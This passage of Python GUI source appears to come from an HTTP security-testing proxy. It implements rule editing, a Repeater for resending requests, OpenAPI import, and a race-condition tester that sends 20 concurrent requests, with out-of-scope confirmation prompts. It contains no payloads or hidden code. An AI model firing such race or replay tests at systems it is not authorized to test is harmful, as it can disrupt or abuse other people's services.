        self.rw_table.itemChanged.connect(self._rw_edited)

    def _rw_edited(self, item, col):
        from ..security.rewrite import Rule
        idx = item.data(0, Qt.ItemDataRole.UserRole)
        if idx is None or idx >= len(self.win.rules.rules):
            return
        r: Rule = self.win.rules.rules[idx]
        r.enabled = item.checkState(0) == Qt.CheckState.Checked
        r.name, r.host_glob, r.header, r.match, r.replace = (item.text(i) for i in range(1, 6))
        self.win.save_rules()

    def _rw_add(self):
        from ..security.rewrite import Rule
        self.win.rules.rules.append(Rule(True, "New rule", "*", "User-Agent", "", "Wyrm/1.0"))
        self.win.save_rules()
        self._rw_refresh()

    def _rw_remove(self):
        it = self.rw_table.currentItem()
        if it is not None:
            idx = it.data(0, Qt.ItemDataRole.UserRole)
            if idx is not None and idx < len(self.win.rules.rules):
                del self.win.rules.rules[idx]
                self.win.save_rules()
                self._rw_refresh()

    def _rw_export(self):
        if not getattr(self.win, "rules", None) or not self.win.rules.rules:
            self.win.toast("No rules to export yet — add one first.", 3000)
            return
        path, _ = QFileDialog.getSaveFileName(self, "Export Match & Replace rules", "match-replace-rules.json",
                                              "JSON (*.json);;All files (*)")
        if not path:
            return
        try:
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(self.win.rules.export_text())
            self.win.toast(f"Exported {len(self.win.rules.rules)} rule(s)")
        except OSError as e:
            QMessageBox.warning(self, "Export", f"Could not write file: {e}")

    def _rw_import(self):
        from ..security.rewrite import RuleSet
        path, _ = QFileDialog.getOpenFileName(self, "Import Match & Replace rules", "",
                                              "JSON (*.json);;All files (*)")
        if not path:
            return
        try:
            with open(path, encoding="utf-8") as fh:
                new_rules = RuleSet.parse_rules(fh.read())
        except (OSError, ValueError) as e:
            QMessageBox.warning(self, "Import", f"Couldn't import rules: {e}")
            return
        if not new_rules:
            self.win.toast("That file has no rules.", 3000)
            return
        self.win.rules.rules.extend(new_rules)   # append, so existing rules aren't clobbered
        self.win.save_rules()
        self._rw_refresh()
        self.win.toast(f"Imported {len(new_rules)} rule(s) — appended to your list")

    def compare_add(self, text: str):
        """Send a request/response into the Comparer (fills A first, then B)."""
        self._select_tool("Comparer")
        if not self.cmp_a.toPlainText().strip():
            self.cmp_a.setPlainText(text)
        else:
            self.cmp_b.setPlainText(text)

    @staticmethod
    def _pretty_json(body: str) -> str:
        """Pretty-print a JSON body so it's readable in the editor; unchanged if it isn't JSON."""
        t = (body or "").strip()
        if not t or t[0] not in "{[":
            return body or ""
        import json
        try:
            return json.dumps(json.loads(t), indent=2, ensure_ascii=False)
        except ValueError:
            return body or ""

    def _r_beautify_body(self):
        t = self.r_body.toPlainText().strip()
        if not t:
            return
        pretty = self._pretty_json(t)
        if pretty.strip() == t:
            self.win.toast("Request body isn't valid JSON — nothing to format.", 3000)
            return
        self.r_body.setPlainText(pretty)

    def _r_paste_raw(self):
        raw = QGuiApplication.clipboard().text()
        if not raw.strip():
            self.win.toast("Clipboard is empty — copy a raw HTTP request or a curl command first.", 3000)
            return
        is_curl = raw.lstrip().lower().startswith("curl ")
        try:
            req = reqexport.parse_curl(raw) if is_curl else reqexport.parse_raw(raw)
        except ValueError as e:
            self.win.toast(f"Couldn't parse the clipboard ({'curl command' if is_curl else 'raw HTTP request'}): {e}", 4000)
            return
        self._r_new_session(req["method"], req["url"],
                            "\n".join(f"{k}: {v}" for k, v in req["headers"].items()),
                            self._pretty_json(req["body"]))
        self._r_relabel()
        self.win.toast(f"Loaded {'curl command' if is_curl else 'raw request'} into a new Repeater tab.")

    def _r_race(self, n: int = 20):
        """Fire n copies of the current request concurrently and report whether a single-use action raced."""
        from ..security import desync
        method, url, headers_text, body = self._r_live()
        url = url.strip()
        host = urlparse(url).hostname or ""
        if not host:
            return
        eng = self.win.engagement
        if not (eng and eng.scope and eng.in_scope(host) is True) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Race test an out-of-scope host?",
                f"<b>{host}</b> is not confirmed in scope. A race test sends {n} requests at once. "
                "Only test systems you are authorized to. Continue?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return
            self._confirmed_hosts.add(host)
        headers = tools.parse_headers(headers_text)
        px, verify = self.win.proxies(), self.win.verify_tls()
        self.r_race.setEnabled(False)
        self.r_busy.start(f"Racing {n} parallel requests…")

        def work():
            from concurrent.futures import ThreadPoolExecutor
            def one(_i):
                try:
                    return tools.timed_request(method, url, headers, body, px, verify)["status"]
                except Exception:  # noqa: BLE001
                    return 0
            with ThreadPoolExecutor(max_workers=n) as ex:
                codes = list(ex.map(one, range(n)))
            return codes, desync.analyze_race(codes)

        def done(ok, res):
            self.r_race.setEnabled(True)
            self.r_busy.stop()
            if not ok:
                self.r_resp.setHtml(f"<pre style='color:#da1e28'>Race failed: {escape(str(res))}</pre>")
                return
            codes, verdict = res
            from collections import Counter
            dist = ", ".join(f"{c}×{n}" for c, n in sorted(Counter(codes).items()))
            col = "#da1e28" if verdict["raced"] else "#24a148"
            self.r_resp.setHtml(
                f"<p style='color:{col}'><b>{'⚠ Race condition' if verdict['raced'] else 'No race observed'}</b></p>"
                f"<p>{escape(verdict['note'])}</p>"
                f"<p style='color:#8d8d8d'>Status codes: {escape(dist)}</p>"
                "<p style='color:#8d8d8d'>Concurrent-burst test; for a tighter window confirm with a single-packet "
                "(HTTP/2) attack.</p>")
        self.win.runner.run(work, done)

    def _r_import_api(self):
        """Import an OpenAPI/Swagger, Postman or GraphQL description → pick a request → load it into Repeater."""
        from PySide6.QtWidgets import QDialog, QDialogButtonBox, QListWidget
        from ..security import apispec
        dlg = QDialog(self)
        dlg.setWindowTitle("Import API description")
        lay = QVBoxLayout(dlg)
        lay.addWidget(QLabel("Paste an OpenAPI/Swagger (JSON), Postman collection, or GraphQL introspection result "
                             "— or load a file."))
        base_row = QHBoxLayout()
        base_row.addWidget(QLabel("Base URL"))
        base = mono(QLineEdit())
        base.setPlaceholderText("optional — overrides the spec's server, e.g. https://api.target.com")
        base_row.addWidget(base, 1)
        lay.addLayout(base_row)
        src = mono(QPlainTextEdit())
        src.setPlaceholderText("Paste the API description here…")
        lay.addWidget(src, 1)
        listw = QListWidget()
        lay.addWidget(listw, 1)
        status = QLabel("")
        status.setObjectName("Muted")
        status.setWordWrap(True)
        lay.addWidget(status)
        reqs: list = []

        def do_parse():
            listw.clear()
            reqs.clear()
            try:
                parsed = apispec.parse(src.toPlainText(), base.text().strip() or None)
            except ValueError as e:
                status.setText(f"⛔ {e}")
                return
            reqs.extend(parsed)
            for r in parsed:
                listw.addItem(f"{r.method:6} {r.name}  —  {r.full_url()[:80]}")
            status.setText(f"Parsed {len(parsed)} request(s) ({parsed[0].source if parsed else '—'}). "
                           "Select one and Load, or double-click.")

        def do_load():
            i = listw.currentRow()
            if not (0 <= i < len(reqs)):
                return
            r = reqs[i]
            hdrs = dict(r.headers)
            self._r_new_session(r.method, r.full_url(),
                                "\n".join(f"{k}: {v}" for k, v in hdrs.items()), r.body or "")
            self._r_relabel()
            self.win.toast(f"Loaded “{r.name}” into a new Repeater tab.")
            dlg.accept()

        btn_row = QHBoxLayout()
        b_file = QPushButton("Load file")
        b_file.setToolTip("Read an API description from a .json/.yaml file into the box above")
        b_file.clicked.connect(lambda: self._api_load_file(src))
        b_parse = QPushButton("Parse")
        b_parse.setObjectName("Primary")
        b_parse.setToolTip("Parse the description and list the requests it defines")
        b_parse.clicked.connect(do_parse)
        btn_row.addWidget(b_file)
        btn_row.addWidget(b_parse)
        btn_row.addStretch(1)
        lay.addLayout(btn_row)
        listw.itemDoubleClicked.connect(lambda _i: do_load())
        bb = QDialogButtonBox()
        load_btn = bb.addButton("Load into Repeater", QDialogButtonBox.ButtonRole.AcceptRole)
        load_btn.setToolTip("Open the selected request in a new Repeater tab")
        bb.addButton(QDialogButtonBox.StandardButton.Close)
        load_btn.clicked.connect(do_load)
        bb.rejected.connect(dlg.reject)
        lay.addWidget(bb)
        dlg.resize(640, 520)
        dlg.exec()

    def _api_load_file(self, target: QPlainTextEdit):
        path, _ = QFileDialog.getOpenFileName(self, "Open API description", "",
                                              "API specs (*.json *.yaml *.yml);;All files (*)")
        if path:
            try:
                with open(path, encoding="utf-8", errors="replace") as fh:
                    target.setPlainText(fh.read())
            except OSError as e:
                self.win.toast(f"Couldn't read the file: {e}", 3000)

    def _r_copy_as(self, lang):
        method, url, headers_text, body = self._r_live()
        req = {"method": method, "url": url.strip(),
               "headers": tools.parse_headers(headers_text), "body": body}
        if not req["url"]:
            self.win.toast("Nothing to copy — enter a URL first.", 3000)
            return
        try:
            QGuiApplication.clipboard().setText(reqexport.to_code(req, lang))
            self.win.toast(f"Request copied as {lang}.")
        except ValueError as e:
            self.win.toast(str(e), 3000)

    def load_request(self, method, url, headers: dict, body: str = ""):
        self._select_tool("Repeater")
        # open each sent request in its own tab so earlier ones are never lost; show JSON bodies pretty-printed
        self._r_new_session(method or "GET", url, "\n".join(f"{k}: {v}" for k, v in headers.items()),
                            self._pretty_json(body or ""))
        self._r_relabel()

    def _send(self):
        method, url, headers_text, body = self._r_live()
        url = url.strip()
        host = urlparse(url).hostname or ""
        if not host:
            return
        eng = self.win.engagement
        # allow any target; if an engagement is set and the host is out of scope, confirm once (don't hard-block)
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Send to out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Only send requests to systems you are authorized to test. Send anyway?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return
            self._confirmed_hosts.add(host)
        self.r_send.setEnabled(False)
        self.r_resp.clear()
        self.r_busy.start("Sending request…")
        args = (method, url, headers_text, body,
                self.win.proxies(), self.win.verify_tls(), self.r_follow.isChecked())

        def done(ok, r):
            self.r_send.setEnabled(True)
            self.r_busy.stop()
            if ok:
                self.r_resp.setHtml(_format_response(r))
                self._last_body = r.get("body", "")
            else:
                self.r_resp.setHtml(f"<pre style='color:#da1e28'>Error: {escape(str(r))}</pre>")
                self._last_body = ""
            self._resp_view("raw")
            self._r_capture()   # keep the response with its session tab
            self._r_relabel()
        self.win.runner.run(lambda: tools.send_request(*args), done)

    def _resp_view(self, key):
        for k, b in self.r_seg.items():
            b.setChecked(k == key)
        if key == "preview":
            if self.r_preview is None:
                from PySide6.QtGui import QColor
                from PySide6.QtWebEngineWidgets import QWebEngineView
                from PySide6.QtWebEngineCore import QWebEngineSettings
                self.r_preview = QWebEngineView()
                self.r_preview.settings().setAttribute(QWebEngineSettings.WebAttribute.JavascriptEnabled, False)
                # macOS composites an unpainted web-view surface as BLACK (Windows fills it): force an opaque white
                # page background so a response with no background of its own renders white, like a browser.
                self.r_preview.page().setBackgroundColor(QColor("white"))
                self.r_preview.loadFinished.connect(self._preview_done)
                self.r_resp_stack.addWidget(self.r_preview)
            self.r_resp_stack.setCurrentWidget(self.r_preview)
            body = getattr(self, "_last_body", "")
            if body:
                self._previewing = True
                self.r_busy.start("Rendering preview…")
                self._preview_timeout.start()
            self.r_preview.setHtml(body or "<p style='color:gray'>No response yet.</p>")
        else:
            self._preview_done()
            self.r_resp_stack.setCurrentWidget(self.r_resp)

    def _preview_done(self, *_):
        # only our own spinner: never hide the "Sending request…" one
        if getattr(self, "_previewing", False):
            self._previewing = False
            self._preview_timeout.stop()
            self.r_busy.stop()
